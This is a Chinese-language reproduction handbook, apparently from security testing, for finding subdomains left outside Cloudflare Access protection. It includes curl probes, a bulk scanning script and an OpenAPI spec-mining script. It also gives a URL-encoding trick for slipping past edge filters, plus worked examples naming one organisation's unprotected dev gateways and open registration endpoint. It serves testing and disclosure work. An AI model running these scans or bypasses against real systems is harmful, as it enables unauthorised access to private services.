# Cloudflare Access 覆盖遗漏 → 内部微服务 / 整套 dev 环境公网未授权（复现手册）

## 0. 适用场景 / 前提
- 组织用 Cloudflare Zero Trust（Access）保护内部平台（bytebase / argo / grafana / admin-* / nacos-* 等）。
- Access 是**按 hostname 挂策略**的：新上线或临时拉起的子域没有加入 Access application，就完全没有边缘鉴权，DNS 一旦公网解析就直接打到源站进程。
- 前置：目标根域可解析；无需任何凭据。

## 1. 快速验证（三步）

```bash
H=api-dev-price.<ROOT>
A='Mozilla/5.0'

# ① 文档页是否暴露
curl -4 -sk --noproxy '*' -A "$A" -D- -o /dev/null "https://$H/swagger"
#   命中: HTTP 200 + text/html + 正文含 spec-url="/api.json"（Redoc）

# ② 完整 API 契约
curl -4 -sk --noproxy '*' -A "$A" "https://$H/api.json" | head -c 400
#   命中: {"openapi":"3.x", ... "title":"infini-price-api"}，paths 里有真实路由

# ③ 业务进程是否直连公网
curl -4 -sk --noproxy '*' -A "$A" "https://$H/"
#   命中: {"code":0,"message":"","data":null}   ← Go/PHP 业务信封，不是 CF 错误页

# ④ 阴性对照（关键）：同域其它内部平台应被 Access 拦
for h in bytebase argo-prod grafana-prod admin-dev; do
  printf '%-14s ' "$h"
  curl -4 -sk --noproxy '*' -A "$A" -o /dev/null -w '%{http_code} %{redirect_url}\n' "https://$h.<ROOT>/"
done
#   期望: 302 https://<team>.cloudflareaccess.com/cdn-cgi/access/login/<host>
```

三条 ①②③ 同时成立、且 ④ 出现 302 到 cloudflareaccess.com ⇒ **Access 覆盖遗漏**（不是有意的公共接口）。

## 2. 批量扫描脚本

```bash
#!/usr/bin/env bash
# cf_access_coverage_gap.sh <root-domain> [subs.txt]
# subs.txt 每行一个子域；不传则尝试 subfinder 实时枚举
set -u
ROOT="${1:?usage: $0 <root-domain> [subs.txt]}"
SUBS="${2:-}"
A='Mozilla/5.0'
TMP=$(mktemp)

if [ -n "$SUBS" ] && [ -f "$SUBS" ]; then
  HOSTS=$(cat "$SUBS")
else
  HOSTS=$(subfinder -d "$ROOT" -silent 2>/dev/null)
fi

echo "== 1) 根路径分类 =="
for h in $HOSTS; do
  meta=$(curl -4 -sk --noproxy '*' -A "$A" -m 10 -o "$TMP" \
        -w '%{http_code}|%{size_download}|%{content_type}|%{redirect_url}' "https://$h/" 2>/dev/null) || continue
  code=${meta%%|*}; rest=${meta#*|}
  size=${rest%%|*}; rest=${rest#*|}
  ctype=${rest%%|*}; redir=${rest#*|}
  first=$(head -c 200 "$TMP" | tr -d '\r\n')

  case "$code" in
    30*)
      if printf '%s' "$redir" | grep -q 'cloudflareaccess\.com'; then
        echo "[PROTECTED ] $h -> $redir"
      else
        echo "[REDIRECT  ] $h -> $redir"
      fi ;;
    200)
      if printf '%s' "$first" | grep -qE '"(code|message|data|success)"[[:space:]]*:'; then
        echo "[DIRECT-API] $h ${size}B $ctype | $first"
      elif printf '%s' "$first" | grep -qiE 'swagger|redoc|spec-url'; then
        echo "[DOC-UI    ] $h ${size}B $ctype"
      elif printf '%s' "$first" | grep -qiE '<title>.*(cloudflare|error)'; then
        echo "[CF-ERR    ] $h ${size}B"
      else
        echo "[HTML/OTHER] $h ${size}B $ctype"
      fi ;;
    *) echo "[$code      ] $h ${size}B $ctype" ;;
  esac
done

echo
echo "== 2) 对疑似主机探文档路径 =="
PATHS="/swagger /swagger/index.html /swagger-ui.html /api.json /openapi.json /v3/api-docs /v2/api-docs /docs /redoc"
for h in $HOSTS; do
  for p in $PATHS; do
    r=$(curl -4 -sk --noproxy '*' -A "$A" -m 8 -o "$TMP" \
        -w '%{http_code}|%{size_download}|%{content_type}' "https://$h$p" 2>/dev/null) || continue
    case "$r" in
      200\|*)
        if head -c 300 "$TMP" | grep -qiE 'openapi|swagger|redoc|spec-url'; then
          echo "HIT $h$p  $r"
        fi ;;
    esac
  done
done
rm -f "$TMP"
```

## 3. 从 spec 里榨情报（只读）

```bash
curl -4 -sk --noproxy '*' "https://<host>/api.json" -o spec.json
python3 - <<'PY'
import json
s = json.load(open('spec.json'))
print('title   :', s.get('info', {}).get('title'))
print('version :', s.get('info', {}).get('version'))
print('servers :', s.get('servers'))
for p, item in s.get('paths', {}).items():
    methods = ','.join(m.upper() for m in item if m in
        ('get','post','put','delete','patch'))
    desc = ' '.join(str(v.get('description','')) for v in item.values())[:120]
    print(f'{methods:18} {p}  {desc}')
# 内部包名经常藏在 description / operationId / tags 里
print('---raw hints---')
raw = json.dumps(s)
for kw in ('github.com', 'gitlab', '.api.', 'internal', 'grpc'):
    if kw in raw:
        print(kw, 'present')
PY
```

**只读纪律**：拿到契约后不要打 `/quote/swap`、`/transfer`、`/withdraw`、`/trade`、`/admin/*` 写接口；先用 405/401 或必然不存在的参数做通道判定，写操作要单独授权。

## 4. 判据汇总

| 现象 | 结论 |
|---|---|
| 200 + `{"code":0,...}` 业务信封 | 进程直连公网，无网关鉴权 |
| 200 + Redoc/Swagger HTML，spec-url 指向 `/api.json` | 契约全量暴露 |
| 200 + `/api.json` 含 paths + 内部包名 | 内部路由/服务结构泄露，后续攻击的精确靶点 |
| 302 → `<team>.cloudflareaccess.com/cdn-cgi/access/login/<host>` | Access 正常生效（阴性对照/基线） |
| 200 + Cloudflare 1033/错误页 | Argo Tunnel 配置问题，不是鉴权绕过 |

## 5. 常见失败原因 / 误判排除

- **只看到 403/1020**：Access 已挂规则或 WAF 拦截，不是覆盖遗漏；换路径或确认 hostname 是否在 Access 应用列表里。
- **根路径 200 但是 SPA 外壳（大段 HTML + `<div id="root">`）**：那是前端站点，不算业务进程直连；要去找其后端 API 域名。
- **没有阴性对照就下结论**：任何站点都可能"本来就公开"，必须找到同域 302 到 cloudflareaccess.com 的兄弟子域，才能说"覆盖遗漏"。
- **DNS 只有灰云（DNS-only）**：整台主机根本不经过 Cloudflare，Access 无从生效，属于 DNS 架构问题，另作一类记录。
- **同一 IP 多 vhost**：命中后务必确认是正常解析（不是 `/etc/hosts` 或 `--resolve` 假象），并用第二个域名交叉验证是同一后端。
- **被 CF 边缘 400 过滤**：actuator/swagger 类路径可试 `%61` 单字符编码（如 `/swagger` → `/%73wagger`），但不要滥用到业务接口。

## 6. 本次实例 A（infini-labs.xyz，微服务/文档形态）

- `/swagger` → 200 / 1530B，Redoc，`spec-url="/api.json"`
- `/api.json` → 200，`title=infini-price-api`，`paths=/quote/price,/quote/prices,/quote/swap`，描述含 `.../app/infini-price-api.api.quote.v1`
- `/` → 200 `{"code":0,"message":"","data":null}`
- 同族未保护子域：`api-dev-price` / `api-dev-webhook` / `api-sandbox-webhook` / `api-webhook` / `api`
- 阴性对照：`bytebase` / `argo-prod` / `grafana-prod` / `admin-dev` 均 302 → `https://infini-labs.cloudflareaccess.com/...`

## 7. 本次实例 B：整套 dev 环境漏网（production-isomorphic gateway + 开放注册）

同一根域下 `gateway-dev` / `developer-dev` 及整套 dev 前端同样不在 Access 策略内。与实例 A 的区别：这里暴露的不是文档，而是**与生产同构的业务 API**，且有自助注册入口。

```bash
R=infini-labs.xyz

# 组织/开发者控制台路由：路由存在、仅应用层鉴权（200 且未 302 到 Access）
curl -4 -sk --noproxy '*' "https://gateway-dev.$R/console/organization/api/v1/developer/api-keys"
#   → HTTP 200 {"code":401,"message":"Unauthorized","data":null}

# 公开币种接口
curl -4 -sk --noproxy '*' "https://gateway-dev.$R/v1/public/acquiring/currency"
#   → HTTP 200 {"code":401,"message":"Unauthorized","data":null}

# 支付路由：已进入业务逻辑（不是 404/网关拒绝）
curl -4 -sk --noproxy '*' "https://gateway-dev.$R/public/payment/paymentlink/info?url_key=test"
#   → HTTP 200 {"code":44002,"message":"This payment link is no longer available","data":null}

# dev 自助注册入口开放：攻击者可零成本拿 dev 账号
curl -4 -sk --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"email":"test-<rand>@example.com"}' \
  "https://gateway-dev.$R/portal/auth/register/sendCode"
#   → HTTP 200 {"code":0,"message":"","data":{}}
```

dev 前端族（Vercel 托管，均 200）：`auth-dev` / `business-dev` / `app-dev` / `home-dev` / `logos-dev`；`pay-dev` 307 → `/payment`。前端 bundle 里可直接取到：

- `NEXT_PUBLIC_API_BASE_URL=https://gateway-dev.<root>`
- 全量内部路径：`/portal/auth/*`、`/v1/public/acquiring/*`、`/checkout/api/v1/*`

阴性对照仍是 `nacos-prod` / `bytebase` / `grafana-prod` → 302 `https://infini-labs.cloudflareaccess.com/cdn-cgi/access/login/...`，与实例 A 同结论。

**价值与边界**：
- 「开放注册」本身不是鉴权绕过，但它把未授权面从"只读文档"升级为"可自助获得 dev 账号后调用组织/开发者/支付接口"，是业务逻辑与越权测试的跳板。
- dev 与生产是否共库、共密钥、共 KYC/限额策略**必须单独验证**；本次 `is-email-occupied` 在 dev 与 prod 均 404，不能作为账号存在性探针。
- 未取得任何敏感数据，故定 medium；一旦证实 dev 与生产共库，应升为 high/critical。